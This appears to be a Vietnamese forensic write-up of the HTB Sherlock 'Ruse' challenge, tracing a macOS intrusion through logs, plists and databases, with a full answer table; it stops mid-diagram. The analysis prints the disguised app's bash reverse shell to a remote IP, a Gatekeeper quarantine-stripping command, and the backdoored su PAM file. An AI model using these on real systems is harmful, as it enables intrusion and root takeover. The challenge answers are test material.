---
title: "Ruse"
description: "An organization's macOS system was compromised after an attacker gained initial access through a disguised entity. The intrusion escalated privileges,..."
pubDate: 2026-05-27
lang: vi
category: writeup
ctf: "HTB Sherlock"
difficulty: "Hard"
tags:
  - "Writeup"
  - "DFIR"
  - "HTB"
  - "Sherlock"
cover: "/images/covers/ruse.png"
---

### 1. Description
* **Given:** một thư mục tên `ireks-Mac_20250308_160413`
* **Description:** An organization's macOS system was compromised after an attacker gained initial access through a disguised entity. The intrusion escalated privileges, established persistence, and enabled unauthorized remote access. You have been hired as a forensic analyst to examine the provided artifacts and reconstruct the attacker's actions.
* **Hints:**
    * Không có hint.
* **Difficulty:** Hard 

### 2. Investigation
#### First Analysis
Trước khi đi sâu vào các forensic artifact, chúng ta cần hiểu bản chất của bằng chứng được cung cấp. Dựa trên quy ước đặt tên thư mục (`<Hostname>_<YYYYMMDD>_<HHMMSS>`) và sự xuất hiện của các log đã xử lý bên cạnh các thư mục raw, artifact này là một **macOS Forensic Triage Collection**.

Bộ dữ liệu này được thu thập từ một host tên **ireks-Mac**, vào ngày **8 tháng 3 năm 2025,** lúc **16:04:13**. Dưới đây là cấu trúc của bằng chứng:

![](/images/posts/ruse/pic1.png)

![](/images/posts/ruse/pic2.png)

> * **Root Directory**:
>   * `ireks-Mac-Triage`: Đây là thư mục chính chứa các macOS forensic artifact đã được thu thập.
>   * `Full_file_listing.txt`: Danh sách toàn bộ file có mặt trên hệ thống mục tiêu.
>   * `ireks-Mac_20250308_160413_File_Hashes.txt`: Các mã hash mật mã của các file được thu thập nhằm xác minh tính toàn vẹn dữ liệu.
>   * `ireks-Mac_20250308_160413_Processing_Details.txt`: Execution log do công cụ triage sinh ra trong quá trình thu thập.
> * Bên trong **ireks-Mac-Triage**:
>   * `fsevents`: File System Events logs. Theo dõi việc tạo, sửa đổi và xóa file theo thời gian.  
>   * `Library`: Các thiết lập toàn hệ thống và dữ liệu ứng dụng. Là vị trí phổ biến cho malware persistence (ví dụ: LaunchDaemons).
>   * `private`: Chứa các thư mục cốt lõi, bị ẩn của macOS như `/etc` (configs), `/var` (logs), và `/tmp` (temporary files).
>   * `spotlight`: Dữ liệu chỉ mục tìm kiếm Spotlight. Hữu ích để tìm xem user đã tìm kiếm và truy cập những gì.
>   * `System`: Các file và binary cốt lõi của hệ điều hành macOS.
>   * `UnifiedLogs`: Hệ thống Unified Logging hiện đại của macOS. Rất quan trọng để phân tích các sự kiện hệ thống, ứng dụng và bảo mật.
>   * `Users`: Các user profile. Chứa tài liệu cá nhân, lịch sử trình duyệt, file tải xuống, lịch sử terminal và persistence ở cấp user (`~/Library`).

Bên trong thư mục `Users` có `Deleted User` và `irek`, cả hai đều cung cấp thông tin hữu ích cho quá trình điều tra:

![](/images/posts/ruse/pic3.png)

Sau vài bước kiểm tra ban đầu, mình mở thư mục được cung cấp bằng `FTK Imager` để bắt đầu trả lời các câu hỏi:

![](/images/posts/ruse/pic4.png)

#### Task 1:
```text
What is the version of the MacOS system?
```

Để tìm chính xác phiên bản macOS của hệ thống bị xâm nhập, chúng ta cần kiểm tra file property list cốt lõi của hệ thống nằm tại:

```text
ireks-Mac-Triage/System/Library/CoreServices/SystemVersion.plist
```

![](/images/posts/ruse/pic5.png) 

Dựa trên key `ProductVersion` bên trong file, chúng ta có thể xác nhận phiên bản OS là `13.0`.

Vậy đáp án là: `13.0`

#### Task 2
```text
What is the name of the malicious entity responsible for the initial access?
```

Câu hỏi yêu cầu tên của **initial entity**, nên khả năng cao nó sẽ xuất hiện trong một trong các thư mục user. Vì một user đã bị xóa, trước tiên mình phân tích `irek`. 

Bên trong `irek/.Trash`, mình tìm thấy vài file tên `Scientific-Calculator.app`, cùng toàn bộ các file `.gz`, `.zip` và bản giải nén của nó ở đây:

![](/images/posts/ruse/pic6.png)

Hơn nữa, trong `irek/Library/Safari`, nơi lưu toàn bộ sự kiện của Safari, mình tìm thấy 2 file: `Downloads.plist` và `History.db`:

> `History.db`: Một SQLite database ghi lại toàn bộ lịch sử duyệt web của user trên Safari.
> `Downloads.plist`: Một file theo dõi tất cả hoạt động tải file được thực hiện qua Safari.

![](/images/posts/ruse/pic7.png)

Với file database, mình nạp nó vào `DB Browser for SQLite`, lọc bảng `history_visit` và thấy chính file `Scientific-Calculator.app` được tải xuống từ Google Drive, ở bên dưới, nạn nhân cũng nhận ra mình bị hack và tìm cách xóa một username: 

![](/images/posts/ruse/pic8.png)

![](/images/posts/ruse/pic9.png)

Với `Downloads.plist`, mình dùng công cụ `plistutil` trên WSL để xem lại nội dung để double-check:

```bash
plistutil -i ireks-Mac_20250308_160413/ireks-Mac-Triage/Users/irek/Library/Safari/Downloads.plist
```

![](/images/posts/ruse/pic10.png)

![](/images/posts/ruse/pic11.png)

Mọi manh mối đều chỉ về file này, bên cạnh đó thì ta có thể xem payload của malware này tại `Scientific-Calculator.app/Contents/macOS/Scientific-Calculator`:

![](/images/posts/ruse/pic12.png)

```bash
#!/bin/bash
/bin/bash -l > /dev/tcp/192.168.1.2/4242 0<&1 2>&1 # <-> reverse shell
```

Vậy đáp án là: `Scientific-Calculator.app`.

#### Task 3
```text
When did the user first initiate the download of that malicious entity (UTC)?
```

Lệnh `plistutil` cũng cho thấy một key tên `DownloadEntryDateAddedKey` ghi lại thời điểm hệ thống bắt đầu tải một đối tượng, dưới đây là một số key quan trọng khi tải file từ Internet được lưu trong `Downloads.plist`:
> * `<key>DownloadEntryPath</key>`: Đường dẫn tuyệt đối nơi mục tải xuống được lưu trên ổ đĩa local
> * `<key>DownloadEntryDateAddedKey</key>`: Timestamp chính xác khi lượt tải được khởi tạo và thêm vào hàng đợi (UTC)
> * `<key>DownloadEntryProgressBytesSoFar</key>`: Tổng số byte đã tải thành công trước khi tiến trình hoàn tất hoặc dừng lại
> * `<key>DownloadEntryURL</key>`: URL nguồn trực tiếp mà file được tải về.
> * `<key>DownloadEntryQuarantineProperties</key>`: Một dictionary chứa metadata bảo mật được macOS Gatekeeper sử dụng, bao gồm URL gốc, referrer URL và ứng dụng cụ thể thực hiện việc tải xuống.

Vậy đáp án cho câu hỏi này là: `2025-03-07 21:11:56`. 

#### Task 4
```text
What was the timestamp (UTC) of the user's most recent interaction with the malicious file?
```
Câu này bắt đầu cho 1 loạt câu hỏi khó nhất trong bài này, do câu hỏi chỉ hỏi `most recent interaction`, không chỉ định hành động cụ thể nào như `delete`, `run`, `move`, ... nên phạm vi điều tra rất rộng, khiến việc tìm ra đáp án khó hơn nhiều.

Ban đầu, mình đi vào khá nhiều hướng sai. Suy nghĩ đầu tiên của mình là đáp án vẫn đến từ `Downloads.plist`, vì nó đã cho timestamp chính xác của lần tải đầu tiên và lần tải thứ hai. Viết wu thì mới nhận ra hướng đó không hợp lý lắm vì `downloaded` không nhất thiết đồng nghĩa với tương tác.

Hướng sai thứ hai là `History.db`, nơi ta có thể thấy rõ nạn nhân truy cập lại trang Google Drive. Tuy nhiên, các timestamp đó chỉ chứng minh trang web được mở lại, chứ không chứng minh bản thân ứng dụng độc hại được interact.

Mình cũng kiểm tra các artifact như quarantine events và dấu vết các ứng dụng dùng gần đây, nhưng chúng chỉ trỏ tới giai đoạn tải xuống/mở lần đầu hoặc không cung cấp timestamp đủ rõ ràng để ta có thể tự tin gọi đó là lần tương tác cuối cùng. Vì vậy, sau khi loại trừ các hướng đó, mình chuyển trọng tâm sang dấu vết thực thi thực sự.

Sau khi kiểm tra nhiều artifact như Safari history, quarantine events và recent applications, dấu vết đáng tin cậy nhất lại là `launchd` execution log:

> `var/log/com.apple.xpc.launchd/launchd.log`: là file log của `launchd`, trình quản lý tiến trình và hệ thống init của macOS.
>  Nó ghi lại nhiều loại sự kiện có giá trị forensic rất cao, chẳng hạn như:
>  * các process nào được spawn
>  * các service nào được enable, disable hoặc bootstrap
>  * các user session nào được tạo
>  * các ứng dụng nào được khởi chạy qua `launchd` hoặc `xpcproxy`
>  * các daemon hoặc agent nào bị crash, thoát hoặc khởi động lại
>  * các sự kiện liên quan đến LaunchDaemons, LaunchAgents và XPC services
> 
>  * Nó rất hữu ích vì nhiều hành động trên macOS không xuất hiện trực tiếp trong shell history, nhưng vẫn phải đi qua `launchd`, nên các hoạt động thường để lại dấu vết ở đây:
>      * mở một app
>      * bật SSH
>      * spawn `systemsetup`
>      * chạy `sysadminctl`
>      * tạo `user/502`
>      * khởi chạy persistence
>  
>  * Tóm tắt nhanh cách đọc log này:
>      * `(pid/1111 [sysadminctl]) <Notice>`: created nghĩa là process `sysadminctl` vừa được tạo
>      * `(system) <Notice>`: Enabling service com.openssh.sshd nghĩa là dịch vụ SSH đang được bật
>      * `(user/502) <Notice>`: created nghĩa là bootstrap domain cho user UID 502 vừa được tạo, thường gắn với việc tạo user hoặc đăng nhập user
>      * `Bootstrap by launchctl ... succeeded`: nghĩa là service đã được load thành công
>      * `Successfully spawned X because ...`: nghĩa là process hoặc service X thực sự đã được khởi chạy thành công

![](/images/posts/ruse/pic13.png)

Trong bộ triage này, ta tìm thấy 3 file log, tuy nhiên sau khi đối chiếu chéo với timeline ở các artifact trước đó, file có giá trị nhất là:

```text
ireks-Mac-Triage/private/var/log/com.apple.xpc.launchd/launchd.log.2
```

Ta có thể tìm thấy sự kiện spawn thành công gần nhất cho `Scientific-Calculator`, cho thấy lần cuối cùng ứng dụng độc hại thực sự được user tương tác:

![](/images/posts/ruse/pic14.png)

Dòng này cho thấy ứng dụng được khởi chạy lúc `2025-03-07 23:14:37` theo local time. Tuy nhiên, khi mình submit thì bị sai, tại sao vậy?

Điều này xảy ra do sự chênh lệch múi giờ giữa triage và câu hỏi. `private/var/localtime` và `private/etc/log/install.log` tiết lộ múi giờ thực tế của máy triage là `UTC+2`:

![](/images/posts/ruse/pic15.png)

![](/images/posts/ruse/pic16.png)

Vì máy nạn nhân chạy ở `UTC+2`, timestamp UTC sau khi quy đổi là:

`2025-03-07 21:14:37`

Vậy đáp án là: `2025-03-07 21:14:37`

#### Task 5
```text
The attacker used a tool to drop files and bypass Gatekeeper. What is the name of the tool used for this technique?
```

Đây là một câu hỏi khá khó khác (với mình).

(*Note: cần kỹ năng OSINT*)

> **Gatekeeper:** Một cơ chế bảo mật tích hợp giúp thực thi application whitelisting và xác minh code-signing. Gatekeeper chặn lần chạy đầu tiên của các binary tải xuống, kiểm tra chữ ký mật mã và trạng thái Apple Notarization của chúng để đảm bảo phần mềm đến từ nhà phát triển đáng tin cậy và chưa bị chỉnh sửa.

Thông thường, Gatekeeper có thể bị bypass bằng lệnh terminal:

```bash
xattr -dr com.apple.quarantine /path/to/Application.app
```

Tuy nhiên, khi mình kiểm tra toàn bộ bằng chứng trong `Users/irek/.zsh_sessions`, nơi lưu lịch sử lệnh của user `irek`, thì không có thông tin nào hữu ích:

![](/images/posts/ruse/pic17.png)

Vì vậy mình quyết định tìm kiếm một chút trên Internet, sau khi lướt một lúc thì mình tìm thấy [bài viết này](https://unit42.paloaltonetworks.com/gatekeeper-bypass-macos/):

![](/images/posts/ruse/pic18.png)

Bài viết trình bày chi tiết cách một số công cụ không gắn thuộc tính `com.apple.quarantine` cho các file được giải nén hoặc tải xuống, cho phép các binary không đáng tin cậy bypass hoàn toàn Gatekeeper. Bên trong có một đoạn thu hút sự chú ý của mình:

![](/images/posts/ruse/pic19.png)

Nó cho thấy một số công cụ nền tảng Unix dùng để tải ứng dụng bên thứ ba không bị Gatekeeper đánh dấu quarantine, bao gồm `curl` - một công cụ có thể dùng để tải bất kỳ payload nào trực tiếp qua terminal.

Do đó, đáp án là: `curl`.

#### Task 6
```text
What is the full file path of the Mach-O executable crafted by the attacker for privilege escalation?
```

Quay lại `irek/.Trash`, mình thấy một file thực thi đáng ngờ tên `expooo` nằm cùng `overwrite_file.bin`, `race.zip` và `switch_race.c`, dấu hiệu rất rõ cho thấy đây là bộ công cụ phục vụ chuỗi privilege escalation, và `expooo` là một Mach-O binary:

![](/images/posts/ruse/pic20.png)

*(Note: `/Users/irek/.Trash/expooo` không phải là đáp án ở đây)*

Chuỗi hành động khá rõ ràng:
1. Thông qua reverse shell được thiết lập bởi payload ban đầu `Scientific-Calculator`, attacker đã lợi dụng `curl` để tải file `race.zip` từ server của chúng.
2. Sau khi giải nén file archive, chúng lấy được `switch_race.c` và biên dịch nó để tạo ra Mach-O executable cuối cùng là `expooo`.

![](/images/posts/ruse/pic21.png)

Tải binary `expooo` lên [VirusTotal](https://www.virustotal.com/), ta có thể ghép được toàn bộ attack chain:

![](/images/posts/ruse/pic22.png)

CVE bị khai thác là `CVE-2022-46689`, `switch_race.c` là một local privilege escalation exploit lợi dụng lỗ hổng `MacDirtyCOW`. Có sẵn một [PoC](https://github.com/zhuowei/MacDirtyCowDemo) của MacDirtyCOW khớp với trường hợp của chúng ta ở đây:

![](/images/posts/ruse/pic23.png)

> * **How it works:** Binary `expooo` nhận hai tham số: một file hệ thống mục tiêu cần ghi đè và một exploit payload. Nó tạo ra một race condition bằng cách spawn một luồng phụ `switcheroo_thread` liên tục chuyển đổi một vùng ánh xạ bộ nhớ cụ thể `ctx->e0` giữa quyền Read-Only (RO) và Read-Write (RW) mỗi 100 micro giây bằng `vm_map`. Đồng thời, luồng chính gọi `vm_read_overwrite`. Điều này ép XNU kernel ghi payload của attacker trực tiếp vào page cache của file mục tiêu trước khi cơ chế Copy-on-Write (COW) kịp cô lập vùng nhớ một cách an toàn, dẫn đến việc ghi đè file trái phép vĩnh viễn trên đĩa để chiếm quyền root.

Vậy giờ làm sao để tìm đường dẫn tuyệt đối ban đầu của `expooo`?

Mình để ý rằng user `irek` chỉ có 5 thư mục: `.Trash`, `.zsh_sessions`, `Desktop`, `Documents`, `Library`. Ở đây mình chỉ nghi ngờ `Desktop`, `Documents` và `Library`, vì các thư mục còn lại không phải là nơi phổ biến để attacker khai thác.

Tuy nhiên, 2 trong số đó là `Desktop` và `Documents` (kể cả `Downloads` nếu có) đều có một cơ chế bảo mật tên là **TCC** (Transparency, Consent, and Control). Cơ chế này sẽ kiểm tra xem một file có quyền `kTCCServiceSystemPolicy<Folder_Name>Folder` để đọc/ghi trong thư mục đó hay không. Vì ta đều biết `expooo` được biên dịch rồi chạy để leo thang đặc quyền, hệ thống có thể đã sinh ra một bản ghi log kiểm tra quyền của nó trong `TCC.db`:

```text
ireks-Mac_20250308_160413/ireks-Mac-Triage/Users/irek/Library/Application Support/com.apple.TCC/TCC.db
```

Mình dùng `DB Browser for SQLite` để mở database, và ngay ở dòng cuối cùng, giả thuyết của chúng ta đã được xác nhận:

![](/images/posts/ruse/pic24.png)

Vậy đáp án là: `/Users/irek/Desktop/expooo`

#### Task 7
```text
What is the CVE number associated with the exploit leveraged by the attacker?
```

Mình vô tình tìm ra đáp án ngay ở câu hỏi trước đó.

Vậy đáp án là: `CVE-2022-46689`

#### Task 8
```text
During the privilege escalation phase, the attacker mimicked the use of a well-known system file by altering a specific word in its configuration, enabling them to gain a root shell. Based on the comparison between the original file and the modified file, what is the specific word that was changed to facilitate this exploit?
```

Như PoC đã chỉ ra, payload độc hại `overwrite_file.bin` được `expooo` dùng để ghi đè vào một file hệ thống gốc:

```bash
# su: auth account session
auth       sufficient     pam_permit.so 
auth       required       pam_opendirectory.so
account    required       pam_group.so no_warn group=admin,wheel ruser root_only fail_safe
account    required       pam_opendirectory.so no_check_shell
password   required       pam_opendirectory.so
session    required       pam_launchd.so
``` 
 
File này chứa phiên bản đã bị chỉnh sửa của cấu hình PAM (Pluggable Authentication Modules) cho lệnh `su`. So sánh file hệ thống gốc với bản thay thế độc hại cho thấy attacker đã thay PAM module thông thường bằng một module yếu hơn:

![](/images/posts/ruse/pic25.png)

![](/images/posts/ruse/pic26.png)

* hành vi gốc: `pam_rootok.so`
* hành vi đã sửa: `pam_permit.so`

Với `permit`, attacker đã chỉ thị hệ thống xác thực thành công cho bất kỳ ai chạy lệnh `su`, mà không cần hỏi mật khẩu.

Vậy đáp án là: `permit`

#### Task 9 & Task 18
```text
After gaining root privilege, the attacker created a new user, when did he create that user (UTC)?

The legitimate user noticed and deleted the unauthorized account created by the attacker. When did the user initiate the deletion of the attacker-created account (UTC)?
```

Như mình đã đề cập ở trên, để tạo user mới qua terminal, attacker thường dùng `sysadminctl`, và tiến trình này sẽ được giám sát trong một trong các file `launchd.log`. Trong trường hợp này, sau khi lấy được root, điều tương tự đã xảy ra. Vì vậy artifact hữu ích nhất một lần nữa là:

```text
ireks-Mac-Triage/private/var/log/com.apple.xpc.launchd/launchd.log.2
```

Bên trong file này, mình thấy tiến trình `sysadminctl` được tạo vào khoảng `2025-03-07 23:27:57`, đổi sang UTC là `2025-03-07 21:27:57`, tuy nhiên đây không phải đáp án.

![](/images/posts/ruse/pic27.png)

Vì vậy lúc này chúng ta cần một artifact mạnh hơn để chứng minh sự tồn tại của user mới do attacker tạo. Và còn gì mạnh hơn chính thư mục của user đó, nằm trong `Deleted-User`:

![](/images/posts/ruse/pic28.png)

Bên trong chỉ còn lại một artifact duy nhất: `loki.dmg`. Điều này xảy ra vì nạn nhân đã nhận ra máy bị hack và tìm cách xóa user đáng ngờ (trong Task 2 mình đã đề cập đến thông tin này).

> File `.dmg` (Apple Disk Image): một container kỹ thuật số được sử dụng chủ yếu bởi hệ điều hành macOS, có chức năng tương tự như file `.iso` trên Windows.
> `.dmg` được tạo trong 4 trường hợp: 
>   1. Clone/Backup một ổ đĩa/thư mục.
>   2. Lưu trữ thông tin được mã hóa
>   3. Do developer tạo ra để phân phối ứng dụng
>   4. Khi xóa một user (trường hợp challenge này)

Metadata và nội dung của file này có thể đọc bằng `7z l`:

```bash
7z l ireks-Mac_20250308_160413/ireks-Mac-Triage/Users/Deleted-Users/loki.dmg
```

![](/images/posts/ruse/pic29.png)

![](/images/posts/ruse/pic30.png)

Sự chênh lệch giữa process `sysadminctl` trong `launchd` log và metadata của `loki.dmg` có thể hiểu là attacker thực tế chạy lệnh bash dùng `sysadminctl` để tạo tài khoản mới vào lúc `21:27:57`. Tuy nhiên, hệ thống cần khởi chạy các tiến trình khác trước khi thực sự tạo thư mục user mới, và phải đến `21:28:01` thì `loki` mới hoàn tất việc tạo.

Vậy đáp án là: `2025-03-07 21:28:01` cho Task 9 và `2025-03-08 07:58:55` cho Task 18

#### Task 10
```text
At what point did the attacker successfully enable SSH on the system (UTC)?
```

Để trả lời câu này, mình tiếp tục kiểm tra log `launchd` đó vì việc bật SSH trên macOS cuối cùng sẽ khiến `com.openssh.sshd` được load như một service.

Trong `launchd.log.2`, mình tìm thấy sự kiện bật thành công như sau:

* `Enabling service com.openssh.sshd`
* `Bootstrap by launchctl ... /System/Library/LaunchDaemons/ssh.plist succeeded`

![](/images/posts/ruse/pic31.png)

Sự kiện này xảy ra lúc `2025-03-07 23:36:14` giờ địa phương, quy đổi sang UTC là:

`2025-03-07 21:36:14 UTC`

Vậy đáp án là: `2025-03-07 21:36:14`

#### Task 11
```text
The user noticed unusual activity on his laptop. After monitoring the situation for a period of time, he proceeded to shut down the device. A day after, he turned on his laptop. At what time (UTC) did he turn on his laptop?
```

Để xác định thời điểm nạn nhân bật lại máy, mình dùng một file log khác:

```text
ireks-Mac-Triage/private/var/log/system.log
```

File log này bắt đầu bằng quá trình bootstrap các dịch vụ hệ thống thông thường khi máy khởi động lại vào ngày hôm sau. Bằng cách đối chiếu các bản ghi boot và hoạt động user đầu tiên, thời điểm bật máy là: `2025-03-08 07:51:38 UTC`

![](/images/posts/ruse/pic32.png)

Vậy đáp án là: `2025-03-08 07:51:38`

#### Task 12
```text
After enabling SSH on the system, the attacker successfully established an SSH connection when the user turned on their machine. Based on the timeline of events, at what specific time (UTC) did the attacker establish the SSH connection to the system?
```

Câu này có thể trả lời bằng cách đối chiếu thời điểm bật máy của nạn nhân với `system.log`, nơi các phiên SSH được ghi lại. Vẫn trong:

```text
ireks-Mac-Triage/private/var/log/system.log
```

Mình tìm thấy sự kiện đăng nhập `sshd` của tài khoản `loki` do attacker tạo:

![](/images/posts/ruse/pic33.png)

Lần đăng nhập đó diễn ra vào lúc `09:54:48` ngày 8 tháng 3 năm 2025. Với cùng độ lệch `UTC+2`, timestamp UTC là: `2025-03-08 07:54:48`

Vậy đáp án là: `2025-03-08 07:54:48`

#### Task 13 & Task 17
```text
The attacker downloaded and dropped a malicious file onto the system to establish persistence. What is the name of this malicious file?

Based on the analysis of the malicious file and its persistence mechanism, what is the most prevalent malware family associated with this attack?
```

Sau khi thiết lập được kết nối SSH, attacker đã thả một persistence payload mới vào bên dưới user profile vừa tạo. Vì vậy mình lại dùng `7z l` để kiểm tra xem có file nào đáng ngờ trong user `loki` không:

![](/images/posts/ruse/pic34.png)

Như chúng ta có thể thấy, có một file rất đáng ngờ tên `b4ckd00r` được tạo trong khoảng thời gian SSH được bật trên máy nạn nhân. Vì vậy mình tiến hành khôi phục dữ liệu của user `loki` bằng `7z x`:

```bash
7z x ireks-Mac_20250308_160413/ireks-Mac-Triage/Users/Deleted-Users/loki.dmg -o"loki_restruction"
```

![](/images/posts/ruse/pic35.png)

Sau khi chạy, ta thu được thư mục đã giải nén:

![](/images/posts/ruse/pic36.png)

File đáng ngờ nằm tại `Desktop/b4ckd00r1`, có thể dùng `strings` để thu được một vài chuỗi cho thấy `b4ckd00r` là một C2 malware:

![](/images/posts/ruse/pic37.png)

![](/images/posts/ruse/pic38.png)

Tải file lên [VirusTotal](https://www.virustotal.com/), ta còn xác định được thêm thông tin về loại và cơ chế hoạt động của malware này:

![](/images/posts/ruse/pic39.png)

![](/images/posts/ruse/pic40.png)

Một số thông tin về malware:
  * Malware family: `Demsty`
  * Thiết lập persistence bằng cách tạo file plist LaunchDaemon/LaunchAgent
  * Thực thi các lệnh nhận được từ C2 server

Vậy đáp án là: `b4ckd00r` cho Task 13 và `Demsty` cho Task 17

#### Task 14
```text
The malicious file created a specific file to ensure the malware runs every time the user logs into the system. What is the name of this file?
```

Theo thông tin do `VirusTotal` cung cấp, loại malware này thường tạo file plist `LaunchDaemon`/`LaunchAgent` giả mạo. Kiểm tra thư mục user, mình tìm thấy LaunchAgent độc hại:

`com.appule.sysetmd.plist`

Lỗi chính tả cố ý trong tên `appule` và `sysetmd` là kỹ thuật masquerading giả danh `apple` và `systemd` (macOS dùng `launchd` chứ không dùng `systemd` như Linux).

Vậy đáp án là: `com.appule.sysetmd.plist`

#### Task 15
```text
The file points to an executable that runs upon user login. What is the full path of this executable file?
```
Dùng `strings` trên file này, tại `<key>ProgramArguments</key>`, nó trỏ tới binary `/Users/loki/.local/bin/sysetmd`:

```bash
strings loki_restruction/Library/LaunchAgents/com.appule.sysetmd.plist
```

![](/images/posts/ruse/pic41.png)

Vậy đáp án là: `/Users/loki/.local/bin/sysetmd`

#### Task 16
```text
What is the MITRE ATT&CK technique ID associated with the persistence mechanism used by the attacker?
```

Vì attacker sử dụng một file `.plist` để payload tự động chạy khi user đăng nhập, kỹ thuật persistence trên MITRE ATT&CK tương ứng là `T1543`, do thư mục ta tìm thấy payload là `LaunchAgents`, nên đáp án phải là `T1543.001` - **Create or Modify System Process: Launch Agent**:

![](/images/posts/ruse/pic42.png)

![](/images/posts/ruse/pic43.png)

Vậy đáp án là: `T1543.001`

### 3. Questions and Answers
<table style="width: 100%; border-collapse: collapse; color: #ffffff; background-color: #1e1e1e; font-family: sans-serif;">
  <thead>
    <tr style="background-color: #333333;">
      <th style="border: 1px solid #444444; padding: 10px; text-align: center; width: 5%;">Task</th>
      <th style="border: 1px solid #444444; padding: 10px; text-align: center; width: 55%;">Question</th>
      <th style="border: 1px solid #444444; padding: 10px; text-align: center; width: 40%;">Answer</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">1</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What is the version of the MacOS system?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">13.0</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">2</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What is the name of the malicious entity responsible for the initial access?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Scientific-Calculator.app</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">3</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">When did the user first initiate the download of that malicious entity (UTC)?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">2025-03-07 21:11:56</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">4</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What was the timestamp (UTC) of the user's most recent interaction with the malicious file?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">2025-03-07 21:14:37</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">5</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The attacker used a tool to drop files and bypass Gatekeeper. What is the name of the tool used for this technique?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">curl</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">6</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What is the full file path of the Mach-O executable crafted by the attacker for privilege escalation?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">/Users/irek/Desktop/expooo</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">7</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What is the CVE number associated with the exploit leveraged by the attacker?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">CVE-2022-46689</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">8</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">During the privilege escalation phase, the attacker mimicked the use of a well-known system file by altering a specific word in its configuration, enabling them to gain a root shell. Based on the comparison between the original file and the modified file, what is the specific word that was changed to facilitate this exploit?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">permit</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">9</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">After gaining root privilege, the attacker created a new user, when did he create that user (UTC)?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">2025-03-07 21:28:01</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">10</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">At what point did the attacker successfully enable SSH on the system (UTC)?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">2025-03-07 21:36:14</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">11</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The user noticed unusual activity on his laptop. After monitoring the situation for a period of time, he proceeded to shut down the device. A day after, he turned on his laptop. At what time (UTC) did he turn on his laptop?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">2025-03-08 07:51:38</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">12</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">After enabling SSH on the system, the attacker successfully established an SSH connection when the user turned on their machine. Based on the timeline of events, at what specific time (UTC) did the attacker establish the SSH connection to the system?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">2025-03-08 07:54:48</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">13</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The attacker downloaded and dropped a malicious file onto the system to establish persistence. What is the name of this malicious file?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">b4ckd00r</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">14</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The malicious file created a specific file to ensure the malware runs every time the user logs into the system. What is the name of this file?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">com.appule.sysetmd.plist</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">15</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The file points to an executable that runs upon user login. What is the full path of this executable file?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">/Users/loki/.local/bin/sysetmd</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">16</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What is the MITRE ATT&CK technique ID associated with the persistence mechanism used by the attacker?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1543.001</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">17</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Based on the analysis of the malicious file and its persistence mechanism, what is the most prevalent malware family associated with this attack?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Demsty</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">18</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The legitimate user noticed and deleted the unauthorized account created by the attacker. When did the user initiate the deletion of the attacker-created account (UTC)?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">2025-03-08 07:58:55</td>
    </tr>
  </tbody>
</table>

### 4. Attack chain
```mermaid
flowchart TD
    classDef red fill:#ff7675,stroke:#2d3436,stroke-width:2px,color:#000000,font-weight:bold;
    classDef orange fill:#ffb142,stroke:#2d3436,stroke-width:2px,color:#000000,font-weight:bold;
